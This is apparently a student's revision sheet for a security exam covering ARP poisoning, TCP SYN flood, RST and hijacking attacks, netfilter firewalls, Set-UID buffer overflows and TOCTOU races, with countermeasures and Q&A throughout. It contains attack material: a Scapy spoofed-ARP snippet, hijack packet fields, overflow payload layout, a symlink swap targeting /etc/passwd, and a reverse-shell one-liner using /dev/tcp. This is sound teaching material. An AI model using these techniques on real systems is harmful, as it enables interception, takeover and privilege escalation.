# Final Exam, Quick Revision Notes

A short companion to the full guide. One idea runs through every topic: **a system trusts input it should have checked.**
ARP trusts any reply, TCP trusts spoofable sequence numbers, `strcpy` trusts the length, the race program trusts the file did not change.

| Topic | The flaw in one line | The real fix |
| :--- | :--- | :--- |
| MAC & ARP | A host caches any ARP reply, no check of who sent it | Static ARP / DAI, or encrypt so intercept is useless |
| TCP | Trust in sequence numbers you can sniff or guess | SYN cookies, randomize ISN, encryption, off-path |
| Firewalls | Stateless rules must open holes for return traffic | Stateful conntrack (allow ESTABLISHED,RELATED) |
| Buffer Overflow | `strcpy` with no length limit on a Set-UID-root program | Safe functions (`strncpy`); then ASLR, canary, NX |
| Race (TOCTOU) | File a name points to changes between check and use | Atomic op / use the fd / drop privilege |

---

## A. MAC & ARP

**Must know**
- Two addresses: **IP** (apps/routing), **MAC** (actual delivery on the wire). On a LAN, delivery is by MAC.
- **Promiscuous mode** = card keeps every frame, not just its own. That is how sniffing works.
- ARP: broadcast **request** "who has this IP?", unicast **reply** "that's me". Answers are cached.
- **The flaw**: a host trusts *any* ARP message, even an unrequested reply. No signature, no sender check.
- Three ways to lie: spoofed **request** (`op=1`), spoofed **reply** (`op=2`), **gratuitous** ARP. Try all three; which sticks depends on the OS.
- **MITM** = poison **both** sides. Then relay:
  - forwarding **ON** = kernel relays, M only **watches**.
  - forwarding **OFF** + script = M relays by hand, can **modify**.
  - no relay = traffic dies (DoS, not MITM).
- **LAN-only**: ARP frames are link-layer; routers do not forward them. "Remote ARP poisoning" is nonsense.

**Code shapes**
```python
# Spoofed reply (op=2) straight to the victim
E = Ether(dst=VICTIM_MAC)
A = ARP(op=2, psrc=spoof_ip, hwsrc=ATTACKER_MAC, pdst=victim_ip, hwdst=VICTIM_MAC)
sendp(E/A)
# MITM: tell A that B_IP is at M_MAC, and tell B that A_IP is at M_MAC (two sends).
```

**Exam traps**
- After editing a relayed packet, **delete IP+TCP checksums** so Scapy recomputes them, else the packet is dropped.
- In the sniff filter use **A's MAC**, not A's IP (an IP filter also catches forwarded copies, causing loops).
- Ping to a **nonexistent LAN host**: never leaves (ARP gets no reply). Ping to an **off-subnet** address: goes to the router's MAC, so a sniffer sees it.

**Q&A**
- **Q: Why do we need ARP?** A: Ethernet delivers by MAC, apps/IP use IP addresses; ARP finds the MAC that owns an IP on the local link.
- **Q: `10.8.8.5` pings `10.8.8.8`, the ARP request fields?** A: Ethernet dst = `ff:ff:ff:ff:ff:ff` (broadcast), src = sender's MAC. Sender IP/MAC = `.5`'s; target IP = `10.8.8.8`, target MAC = `00:00:00:00:00:00` (unknown).
- **Q: Can you poison ARP from a remote machine?** A: No. ARP is link-layer; routers don't forward it. Attacker must be on the same segment. "Remote ARP" news is fake/garbled.
- **Q: For a MITM that modifies A->B packets, what must M do?** A: Poison both A and B, forward packets, intercept each one, edit it, **delete the checksums** so they recompute, resend; keep re-poisoning as caches expire.
- **Q: Forwarding on vs off?** A: ON = kernel relays, M only watches. OFF + script = M relays by hand and can modify. No relay = DoS.
- **Q: Why filter the sniff by A's MAC, not A's IP?** A: Frames from A keep A's source MAC after poisoning; an IP filter also matches forwarded copies and causes loops.

---

## B. TCP

**Must know**
- TCP = reliable ordered byte **stream** over unreliable IP. Every byte has a **sequence number**; the ack means "I have everything up to here". **Every TCP attack rides on these numbers.**
- No message boundaries (two sends may merge or split). **UDP** keeps each datagram whole but has no order/reliability.
- Handshake: **SYN -> SYN+ACK -> ACK**. After SYN+ACK the server holds a half-open record in a small fixed **SYN queue**.
- **SYN flood**: storm of SYNs with fake source IPs, never finish. Fills the queue, new connections to that port fail. Server stays up, existing connections keep working. Fake IPs matter (a real one would answer RST and free the slot).
- **SYN cookies**: store no half-open state; encode it in the ISN, rebuild from the returning ACK. Nothing to exhaust. On under attack.
- **RST attack**: forge a RST with right IPs/ports and a sequence **inside the window**, connection dies. **Works on SSH** too (header is in the clear).
- **Hijacking**: inject a segment with the **exact next sequence number** the server expects; it runs your command. Ack is only loosely checked. **SSH stops it** (injected bytes fail integrity check).
- **Reverse shell** payload: `/bin/bash -i > /dev/tcp/<ip>/<port> 0<&1 2>&1`.
- **Mitnick (blind spoofing)**: silence the trusted host A (SYN-flood it so it can't RST), spoof a SYN from A, guess B's **predictable ISN**, send the final ACK as A. Fix: **randomize ISN**.

**Exam traps**
- Hijack with seq **X+100** instead of X: lands out-of-order, buffered, gap never fills, command never runs. Sequence must be exact.
- RST **does** kill SSH; hijack **does not** work on SSH. Know the difference.
- UDP has **no reset** (connectionless, no state). UDP allows **amplification**, TCP does not (handshake's SYN+ACK goes to the spoofed victim).
- Python SYN flood too slow: queue drains / RSTs clear entries faster than it fills; **C** is fast enough.
- Flooding port 23 does not block port 8023: queue is **per listening socket**.
- SYN flood needs **root** (raw sockets to spoof source IP).

**Hijack packet fields (server acked client seq 1000, client acked server seq 3000)**
- src=client -> dst=server, dport=23. **seq = 1000** (next client byte server expects). **ack = 3000**. data = `"\r <command>\r"`.

**Q&A**
- **Q: Does SYN flooding freeze the server?** A: No. It keeps running, existing connections continue; only new connections to the attacked port fail.
- **Q: Why randomize the source IP in a SYN flood?** A: A real owner would answer the SYN+ACK with a RST that frees the slot; random/dead IPs leave entries to time out and are harder to filter.
- **Q: Flood port 23, can users still telnet to 8023?** A: Yes. The half-open queue is per listening socket (per port).
- **Q: SYN flood without root?** A: No. Spoofing source IPs needs raw sockets, which need root.
- **Q: Are RST attacks effective against SSH?** A: Yes. SSH encrypts payload but the TCP header (RST flag, seq) is plaintext, so a valid in-window RST still kills it.
- **Q: Can you hijack an SSH session?** A: No. Injected bytes fail SSH's integrity (MAC) check and are discarded.
- **Q: Hijack with seq X+100?** A: Fails. Lands out-of-order, buffered, the gap never fills, the command never runs. Seq must be exact; ack is only loosely checked.
- **Q: Is UDP subject to reset attacks?** A: No. UDP is connectionless, no state, no RST.
- **Q: Why UDP amplification but not TCP?** A: UDP needs no handshake; TCP's SYN+ACK goes to the spoofed victim, so the attacker can't drive the large reply.
- **Q: How does Mitnick get B to connect "from A"?** A: Silence A (SYN-flood so it can't RST), spoof a SYN from A, guess B's predictable ISN, send the final ACK as A. Fix: randomize ISN.

---

## C. Firewalls (Netfilter)

**Must know**
- Firewall = one decision per packet: **allow or drop**. Ingress = in, egress = out. Kinds: **packet filter**, **stateful**, **proxy**.
- **Netfilter** = five hooks inside the kernel. **iptables** = the user-space tool that fills them. A kernel module is needed because a normal program can't register a hook.
- **Five hooks** and the path that hits them:
  - **To me** -> PRE_ROUTING, LOCAL_IN
  - **Through me** (router) -> PRE_ROUTING, FORWARD, POST_ROUTING
  - **From me** -> LOCAL_OUT, POST_ROUTING
  - DNAT at PRE_ROUTING, SNAT at POST_ROUTING.
- **NF_ACCEPT** does **not** mean "allowed for good"; it passes the packet to the **next** hook, which can still DROP. Functions on one hook run in **priority order, lowest number first**; a DROP stops the rest.
- **Stateless** judges one packet's fields. **Stateful** adds **conntrack**: NEW / ESTABLISHED / RELATED / INVALID, so one rule `--ctstate ESTABLISHED,RELATED` lets replies back without opening high ports. ICMP/UDP get pseudo-connections.
- Same engine also does **NAT**, **load balancing** (`statistic` module), **rate limiting** (`limit` module). **SYNPROXY** answers SYNs for the server with cookies.

**Exam traps**
- Locally generated ICMP hits **LOCAL_OUT then POST_ROUTING** only (not FORWARD). Order functions by priority, lowest first.
- `ufw` is a **front-end** to iptables, not a separate firewall.
- conntrack timeout = the **second number** (seconds remaining): TCP established ~431752s (~5 days), UDP ~1s, ICMP ~29s.

**Code shapes**
```
iptables -A INPUT -s 192.168.10.0/24 -j ACCEPT
iptables -A INPUT -p tcp -d 10.0.20.5 -m multiport --dports 22,23,80,443 -j DROP
# load balance 1/4 each with statistic nth: --every 4, then 3, then 2, then all
```
```c
// hook: get header, drop HTTP to a host
iph = ip_hdr(skb);
if (des_ip == in_aton("10.0.2.5") && ntohs(des_port) == 80) return NF_DROP;
nf_register_hook(&filterHook);   // / nf_unregister_hook in cleanup
```

**Q&A**
- **Q: Why build a kernel module to use netfilter hooks?** A: Packet processing and the hooks live in kernel space; a user program can't register a hook.
- **Q: Which hooks does a forwarded packet (through a router) pass?** A: PRE_ROUTING, FORWARD, POST_ROUTING. (To me: PRE_ROUTING, LOCAL_IN. From me: LOCAL_OUT, POST_ROUTING.)
- **Q: Locally generated ICMP, which hooks and order?** A: LOCAL_OUT then POST_ROUTING only (not FORWARD); on a hook, run functions by priority, lowest number first.
- **Q: "NF_ACCEPT means the packet is accepted." True?** A: No. It passes to the next hook/function, which can still DROP. Final only after all hooks pass.
- **Q: F1->F2->F3 on one hook; F2 returns DROP?** A: F3 is not invoked, dropped immediately. If F2 returns ACCEPT, F3 runs.
- **Q: Benefit of a stateful firewall?** A: Track connections, so one rule `--ctstate ESTABLISHED,RELATED` lets replies back without opening all high ports.
- **Q: SYNPROXY in one line?** A: A netfilter target that answers SYNs for the server with cookies; only a client that sends a valid ACK gets a real connection, flood never reaches the server.
- **Q: What are "connections" for ICMP/UDP in conntrack?** A: Pseudo-connections, ICMP pairs request with reply (short timeout), UDP treats a flow between the same address/port pair as a connection with an idle timeout.
- **Q: Is `ufw` a real firewall?** A: No, a front-end that configures iptables/netfilter underneath.

---

## D. Buffer Overflow (Set-UID)

**Must know**
- Each function gets a stack **frame**: locals, saved frame pointer, **return address** (where to continue). Corrupt the return address and you control the CPU.
- Stack **grows down**, but `strcpy` writes **up**. Overflowing a local buffer spills **upward** into the saved ebp and the return address above it.
- Attack = overwrite the return address to point into **your bytes (shellcode)**; on return the CPU jumps there.
- Two things to find: the **offset** (buffer start to return slot, read in gdb; lecture example `108 + 4 = 112`) and the **address** of the shellcode.
- **NOP sled**: a run of NOPs before the shellcode so the return address only has to land *somewhere* in it.
- **Zero-byte trap**: `strcpy` stops at the first `0x00`, so neither the return address nor the shellcode may contain a zero byte. This is why **64-bit is harder** (addresses have leading zeros).
- **Set-UID root** makes it dangerous: shellcode runs as root. `dash` drops privilege when euid != uid, so shellcode calls **`setuid(0)`** first.

**Countermeasures (each breaks a different link)**
- **Safe functions** (`strncpy` with a length) = the real cure, overflow never happens.
- **ASLR** randomizes the stack base; a hardcoded address misses. Beaten by brute force or a leak.
- **StackGuard canary** sits before the return address; overflow smashes it, check fails, abort.
- **NX (non-exec stack)** stops injected shellcode running. Beaten by **return-to-libc** (reuse existing code).
- Chain is overflow -> aim -> jump -> execute -> with privilege; break any link and it fails.

**Exam traps**
- The jump happens when **`bof`/`foo` returns**, not when `strcpy` returns. (False statement to watch for.)
- Growing the stack upward does **not** fix it (a caller's return address is still reachable). The flaw is the unchecked copy.
- Heap/malloc version is **not** safe: `strcpy` still unbounded (heap overflow).
- **Unknown buffer size**: fill the payload with the **return address repeated** so wherever the slot lands it is overwritten, plus a long NOP sled before the shellcode. One payload covers all sizes.
- Least privilege does **not** fix buffer overflow (injected code can call `setuid(0)` back).

**Attack-string arithmetic (buffer `0xAABB0010`, ret slot `0xAABB0050`)**
- distance = `0x50 - 0x10 = 64` bytes. Bytes 0-63 filler, 64-67 the new return address (point into the sled), 68+ NOP sled + shellcode.

**Q&A**
- **Q: Stack frame layout for `bof(char buffer[24])`?** A: High to low: argument `str`, return address, saved ebp, then `buffer[24]`. `strcpy` writes upward from buffer toward the return address.
- **Q: "The jump happens when `strcpy` returns." True?** A: False. `strcpy` only writes bytes; control jumps when `bof`/`foo` returns using the overwritten address.
- **Q: Is moving the buffer to the heap (malloc) safe?** A: No. `strcpy` is still unbounded, it's now a heap overflow. Fix = bound the copy (`strncpy`).
- **Q: Growing the stack upward, does it fix it?** A: No. A caller's return address is still reachable in the copy direction; the flaw is the unchecked copy.
- **Q: Why does ASLR make overflow harder?** A: It randomizes the stack base each run, so a hardcoded return address rarely lands on the shellcode; attacker must brute-force or leak.
- **Q: One payload for an unknown buffer size?** A: Fill the region with the return address repeated (so whatever slot it lands in is overwritten) and a long NOP sled before the shellcode.
- **Q: Why `setuid(0)` in the shellcode?** A: `dash` drops privilege when euid != uid; `setuid(0)` grabs root back before launching the shell.

---

## E. Race Conditions (TOCTOU)

**Must know**
- Race = two things run at once and the result depends on **who gets there first**.
- **TOCTOU** = a gap between **check** ("may this user write?") and **use** ("open and write"). If the name's target changes in the gap, check and use hit **two different files**.
- Why Set-UID is tricked: it checks with `access()` (**real** UID) then opens with **root** effective UID. Attacker swaps `/tmp/X` after the check, before the open.
- **Symlink swap**: flip `/tmp/X` between a file the attacker owns (to pass `access`) and a link to `/etc/passwd` (so root `open` writes there, adding a root user line).
- **Why it's a race / how to win**: run victim in a loop and swap in a loop; on multi-core the interleaving eventually lines up. **You only need to win once** (two windows = win twice).

**Fixes (by idea)**
- **Atomic op**: check+use as one step (`open(..., O_CREAT|O_EXCL)`), no gap.
- **Use the fd**: check and write the **same open file** (`faccess`/`fstat` on the fd), so the path can't be redirected.
- **Repeat the check** and compare inode: attacker must win many races in a row.
- **Sticky symlink protection** (`fs.protected_symlinks`): kernel won't follow a symlink in `/tmp` unless owners match.
- **Least privilege** (`seteuid` to real user around the access): even a won race opens as the normal user, denied.

**Exam traps**
- Check on a **path** then use = race. Check on an **fd** then use the same fd = **no race**.
- `open()`'s own internal check-then-use is **not** a race (atomic in the kernel on one inode).
- File locks are **advisory** in Unix, they do not close the gap.
- Least privilege **works** here (no injected code), but **does not** transfer to buffer overflow.

**Least-privilege fix shape**
```c
seteuid(getuid());                     // drop root to the real user
if (access("/tmp/XYZ", W_OK) == 0) { f = open(...); write_to_file(f); }
seteuid(0);                            // restore if still needed
```

**Q&A**
- **Q: `access(path)` then `open(path)`, race?** A: Yes, TOCTOU. The path can be swapped between check and use, so they hit different files.
- **Q: `faccess(fd)` on an already-open fd, race?** A: No. The check is bound to the fd (the exact opened file), which can't be swapped by renaming/symlinking a path.
- **Q: `open()`'s own internal check-then-use, a race?** A: No. It's atomic in the kernel on one inode; user space can't swap mid-call.
- **Q: How many races must the attacker win if the program does access+open twice?** A: Two, both opens must hit the target while both checks pass.
- **Q: Fix it by locking the file during the window?** A: No. Unix locks are advisory; the attacker can rename/symlink anyway, and you'd have to open before locking.
- **Q: Can least privilege also defeat buffer overflow?** A: No. Injected code can call `setuid(0)` back. Least privilege closes a timing window, not injected control flow. It does work for TOCTOU.

---

## Last-minute drill

- "Write a snippet" (ARP/TCP spoof, iptables, the fix): memorize the **shape**, right fields in the right places, not exact bytes.
- "Is this a race / safe / true-false": name the **pattern** (TOCTOU, unchecked copy, path-vs-fd, stateless-vs-stateful) and give one reason.
- Countermeasure questions: say **which step** of the attack it breaks.
- Keep straight: RST kills SSH but hijack does not; least privilege fixes TOCTOU but not buffer overflow; ARP/forwarding ON = watch, OFF = modify.
